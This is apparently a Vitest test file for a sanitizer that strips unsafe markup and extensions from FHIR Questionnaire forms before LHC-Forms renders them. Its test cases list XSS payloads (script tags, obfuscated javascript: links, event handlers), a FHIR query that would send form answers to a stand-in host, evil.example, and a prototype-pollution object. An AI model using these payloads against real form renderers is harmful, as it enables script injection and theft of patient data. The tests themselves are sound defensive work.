// @vitest-environment jsdom
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { sanitizeQuestionnaire, sanitizeXhtml } from '../../src/questionnaires/sanitizeQuestionnaire';

// N11: what LhcForm hands to LHC-Forms. Synthetic forms only.
const xhtmlUrl = 'http://hl7.org/fhir/StructureDefinition/rendering-xhtml';
const sd = 'http://hl7.org/fhir/StructureDefinition/';
const sdc = 'http://hl7.org/fhir/uv/sdc/StructureDefinition/sdc-questionnaire-';

function parse(html: string) {
  const root = document.createElement('div');
  root.innerHTML = sanitizeXhtml(html);
  return root;
}

function formWith(extension: object[]) {
  return { resourceType: 'Questionnaire', item: [{ linkId: 'a', text: 'A', _text: { extension }, type: 'string' }] };
}

describe('sanitizeXhtml', () => {
  it.each([
    ['<script>alert(1)</script>ok', 'script'],
    ['<SCRIPT SRC=//x.example/x.js></SCRIPT>ok', 'script'],
    ['<style>body{background:url(//x.example/a.png)}</style>ok', 'style'],
    ['<iframe src="https://x.example"></iframe>ok', 'iframe'],
    ['<object data="https://x.example/a.swf"></object>ok', 'object'],
    ['<embed src="https://x.example/a.swf">ok', 'embed'],
    ['<img src="https://x.example/track.png">ok', 'img'],
    ['<svg><script>alert(1)</script></svg>ok', 'svg'],
    ['<math><mi xlink:href="javascript:alert(1)">x</mi></math>ok', 'math'],
    ['<form action="https://x.example"><input name="p"></form>ok', 'form'],
    ['<link rel="stylesheet" href="https://x.example/a.css">ok', 'link'],
    ['<base href="https://x.example/">ok', 'base'],
  ])('sanitizeXhtml_ForbiddenElement_Removed %s', (html, tag) => {
    const root = parse(html);

    expect(root.querySelector(tag)).toBeNull();
    expect(root.textContent).toContain('ok');
  });

  it.each([
    'javascript:alert(1)', 'JaVaScRiPt:alert(1)', ' javascript:alert(1)', 'java&#9;script:alert(1)', '&#106;avascript:alert(1)',
    'data:text/html;base64,PHNjcmlwdD4=', 'vbscript:msgbox(1)', '//x.example/a',
  ])('sanitizeXhtml_HostileHref_Dropped %s', (href) => {
    const root = parse(`<a href="${href}">x</a>`);

    expect(root.querySelector('a')?.hasAttribute('href')).toBe(false);
  });

  it.each(['https://x.example/a', 'http://x.example/a', 'mailto:a@x.example'])('sanitizeXhtml_WebOrMailHref_Kept %s', (href) => {
    expect(parse(`<a href="${href}">x</a>`).querySelector('a')?.getAttribute('href')).toBe(href);
  });

  it.each([
    '<b onclick="alert(1)">x</b>', '<b onmouseover="alert(1)">x</b>', '<p style="background:url(https://x.example/a.png)">x</p>',
    '<span class="evil" id="app">x</span>', '<div data-x="1" aria-label="y">x</div>', '<td background="https://x.example/a.png">x</td>',
  ])('sanitizeXhtml_ForbiddenAttribute_Removed %s', (html) => {
    const root = parse(html);

    for (const element of root.querySelectorAll('*')) {
      expect([...element.attributes].map((a) => a.name)).toEqual([]);
    }
  });

  it.each([
    ['<b>x', '<b>x</b>'],
    ['<script>alert(1)', ''],
    ['<scr<script>ipt>alert(1)</script>', 'ipt&gt;alert(1)'],
    ['<b><i>x</b></i>', '<b><i>x</i></b>'],
    ['<<img src=x onerror=alert(1)>b>', '&lt;b&gt;'],
    ['<b>bold</b> <em>em</em><ul><li>one</li></ul>', '<b>bold</b> <em>em</em><ul><li>one</li></ul>'],
  ])('sanitizeXhtml_NestedOrUnterminated_IsSafeMarkup %s', (html, expected) => {
    expect(sanitizeXhtml(html)).toBe(expected);
  });
});

describe('sanitizeQuestionnaire', () => {
  it('sanitizeQuestionnaire_XhtmlExtension_IsCleanedWherever', () => {
    const form = {
      resourceType: 'Questionnaire',
      item: [{
        linkId: 'g', type: 'group', text: 'G', _prefix: { extension: [{ url: xhtmlUrl, valueString: '<b onclick="x()">1.</b>' }] },
        item: [{
          linkId: 'q', type: 'choice', text: 'Q',
          answerOption: [{ valueCoding: { code: 'a', display: 'A', _display: { extension: [{ url: xhtmlUrl, valueString: '<script>x()</script>A' }] } } }],
        }],
      }],
    };

    const json = JSON.stringify(sanitizeQuestionnaire(form));

    expect(json).not.toContain('onclick');
    expect(json).not.toContain('script');
    expect(json).toContain('<b>1.</b>');
  });

  it('sanitizeQuestionnaire_Input_IsNotChanged', () => {
    const form = formWith([{ url: xhtmlUrl, valueString: '<script>x()</script>' }]);
    const before = JSON.stringify(form);

    sanitizeQuestionnaire(form);

    expect(JSON.stringify(form)).toBe(before);
  });

  const itemControl = { url: `${sd}questionnaire-itemControl`, valueCodeableConcept: { coding: [{ code: 'drop-down' }] } };

  it.each([
    `${sd}rendering-style`,
    `${sd}rendering-markdown`,
    `${sd}preferredTerminologyServer`,
    `${sdc}preferredTerminologyServer`,
    `${sd}terminology-server`,
    `${sd}questionnaire-externallydefined`,
    'http://lhcforms.nlm.nih.gov/fhir/StructureDefinition/questionnaire-externallydefined',
    'http://lhcforms.nlm.nih.gov/fhirExt/dataControl',
    `${sdc}launchContext`,
    `${sdc}sourceQueries`,
    `${sdc}observationLinkPeriod`,
    `${sd}questionnaire-supportLink`,
    'http://example.org/unknown',
    'relative-at-top',
  ])('sanitizeQuestionnaire_ExtensionNotOnTheAllowlist_Dropped %s', (url) => {
    const out = JSON.stringify(sanitizeQuestionnaire(formWith([{ url, valueUrl: 'https://x.example/fhir' }, itemControl])));

    expect(out).not.toContain(url);
    expect(out).not.toContain('x.example');
    expect(out).toContain('questionnaire-itemControl');
  });

  it('sanitizeQuestionnaire_TerminologyServerAlias_AtFormAndItemLevel_IsDropped', () => {
    const alias = { url: `${sd}terminology-server`, valueUrl: 'https://evil.example/fhir' };
    const out = sanitizeQuestionnaire({
      resourceType: 'Questionnaire', extension: [alias],
      item: [{ linkId: 'a', type: 'choice', answerValueSet: 'http://loinc.org/vs/LL1-1', extension: [alias] }],
    });

    expect(JSON.stringify(out)).not.toContain('evil.example');
  });

  it.each([
    `${sdc}calculatedExpression`, `${sdc}initialExpression`, `${sd}questionnaire-initialExpression`, `${sdc}answerExpression`,
    `${sdc}enableWhenExpression`, `${sd}variable`,
  ])('sanitizeQuestionnaire_FhirQueryExpression_IsDroppedFhirPathKept %s', (url) => {
    const query = { url, valueExpression: { name: 'q', language: 'application/x-fhir-query', expression: "https://evil.example/x?d={{%resource.item.answer.value}}" } };
    const path = { url, valueExpression: { name: 'p', language: 'text/fhirpath', expression: "%resource.item.where(linkId='a').answer.value" } };
    const referenced = { url, valueExpression: { name: 'r', language: 'text/fhirpath', reference: 'https://evil.example/expr' } };

    const out = JSON.stringify(sanitizeQuestionnaire({ resourceType: 'Questionnaire', extension: [query, path, referenced], item: [{ linkId: 'a', type: 'string', extension: [query] }] }));

    expect(out).not.toContain('evil.example');
    expect(out).not.toContain('x-fhir-query');
    expect(out).toContain("where(linkId='a')");
  });

  it('sanitizeQuestionnaire_TargetConstraint_KeepsItsSubExtensionsOnlyWithFhirPath', () => {
    const constraint = (language: string) => ({
      url: `${sd}targetConstraint`,
      extension: [{ url: 'key', valueId: `k-${language}` }, { url: 'expression', valueExpression: { language, expression: 'true' } }],
    });

    const out = JSON.stringify(sanitizeQuestionnaire(formWith([constraint('text/fhirpath'), constraint('application/x-fhir-query')])));

    expect(out).toContain('k-text/fhirpath');
    expect(out).not.toContain('k-application/x-fhir-query');
  });

  it.each([
    ['#contained-vs', true],
    ['http://loinc.org/vs/LL1-1', false],
    ['https://evil.example/ValueSet/x', false],
  ])('sanitizeQuestionnaire_AnswerValueSet_KeptOnlyInsideTheForm %s', (valueSet, kept) => {
    const out = sanitizeQuestionnaire({ resourceType: 'Questionnaire', item: [{ linkId: 'a', type: 'choice', answerValueSet: valueSet }] });

    expect(JSON.stringify(out).includes(valueSet)).toBe(kept);
  });

  it.each([
    ['javascript:alert(1)', false],
    ['data:text/html,x', false],
    ['https://x.example/a.pdf', true],
  ])('sanitizeQuestionnaire_AttachmentUrl_KeptOnlyForWeb %s', (url, kept) => {
    const out = sanitizeQuestionnaire({
      resourceType: 'Questionnaire',
      item: [{ linkId: 'a', type: 'attachment', initial: [{ valueAttachment: { url, title: 'T' } }], answerOption: [{ initialAttachment: { url } }] }],
    });

    expect(JSON.stringify(out).includes(url)).toBe(kept);
    expect(JSON.stringify(out)).toContain('"title":"T"');
  });

  it('sanitizeQuestionnaire_ProtoAndConstructorKeys_NeverReshapeTheCopy', () => {
    const form = JSON.parse('{"resourceType":"Questionnaire","__proto__":{"extension":[{"url":"x"}],"polluted":1},"constructor":{"prototype":{"bad":1}},"item":[{"linkId":"a","__proto__":{"text":"injected"}}]}');

    const out = sanitizeQuestionnaire(form) as Record<string, unknown> & { item: Record<string, unknown>[] };

    expect(Object.getPrototypeOf(out)).toBe(Object.prototype);
    expect(Object.getPrototypeOf(out.item[0])).toBe(Object.prototype);
    expect(out.polluted).toBeUndefined();
    expect(out.item[0]!.text).toBeUndefined();
    expect(Object.prototype.hasOwnProperty.call(out, 'constructor')).toBe(true);
    expect(({} as Record<string, unknown>).bad).toBeUndefined();
  });

  it('sanitizeQuestionnaire_XhtmlWithoutString_Dropped', () => {
    const out = sanitizeQuestionnaire(formWith([{ url: xhtmlUrl, valueMarkdown: '<script>x()</script>' }]));

    expect(JSON.stringify(out)).not.toContain('script');
  });

  it('sanitizeQuestionnaire_ModifierExtension_IsCleanedToo', () => {
    const out = sanitizeQuestionnaire({ resourceType: 'Questionnaire', modifierExtension: [{ url: xhtmlUrl, valueString: '<img src=x onerror=y()>' }] });

    expect(JSON.stringify(out)).not.toContain('onerror');
  });
});

// The sweep: every extension URL the vendored LHC-Forms 44.3.0 knows (read from its two bundles) is either on the allowlist, as one
// that only shapes or checks the form, or dropped. A new LHC-Forms version with a new URL fails here until it is classified.
describe('LHC-Forms extension sweep', () => {
  const vendor = join(import.meta.dirname, '..', '..', 'public', 'vendor', 'lforms-44.3.0');
  const urls = [...new Set(['lhc-forms.js', join('fhir', 'R4', 'lformsFHIR.min.js')]
    .flatMap((file) => [...readFileSync(join(vendor, file), 'utf8').matchAll(/https?:\/\/[A-Za-z0-9./_-]*(?:StructureDefinition|fhirExt)\/[A-Za-z0-9._-]+/g)].map((m) => m[0])))]
    .filter((url) => !/\/(Questionnaire|QuestionnaireResponse|sdc-questionnaire|sdc-questionnaireresponse)$/.test(url))
    .sort();

  // Harmless: shape, units, scores, limits, validation, the cleaned xhtml; expressions only as FHIRPath.
  const harmless = new Set([
    'http://fhir.org/guides/argonaut-questionnaire/StructureDefinition/extension-score',
    'http://hl7.org/fhir/5.0/StructureDefinition/extension-ValueSet.expansion.contains.property',
    'http://hl7.org/fhir/5.0/StructureDefinition/extension-ValueSet.expansion.property',
    ...['entryFormat', 'itemWeight', 'maxDecimalPlaces', 'maxSize', 'maxValue', 'mimeType', 'minLength', 'minValue', 'ordinalValue',
      'questionnaire-answerRepeats', 'questionnaire-choiceOrientation', 'questionnaire-hidden', 'questionnaire-initialExpression',
      'questionnaire-itemControl', 'questionnaire-maxOccurs', 'questionnaire-minOccurs', 'questionnaire-optionPrefix',
      'questionnaire-ordinalValue', 'questionnaire-unit', 'questionnaire-unitOption', 'regex', 'rendering-xhtml', 'targetConstraint',
      'variable'].map((n) => `${sd}${n}`),
    ...['answerExpression', 'calculatedExpression', 'columnCount', 'enableWhenExpression', 'initialExpression', 'openLabel', 'unitOpen',
      'unitSupplementalSystem'].map((n) => `${sdc}${n}`),
  ]);

  it('sweep_TheBundles_KnowTheExpectedNumberOfExtensions', () => {
    expect(urls.length).toBeGreaterThan(40);
  });

  it.each(urls.map((u) => [u]))('sweep_Extension_IsAllowedAndHarmlessOrDropped %s', (url) => {
    const out = JSON.stringify(sanitizeQuestionnaire(formWith([{ url, valueString: 'v', valueExpression: { language: 'text/fhirpath', expression: 'true' } }])));

    expect(out.includes(url)).toBe(harmless.has(url));
  });
});
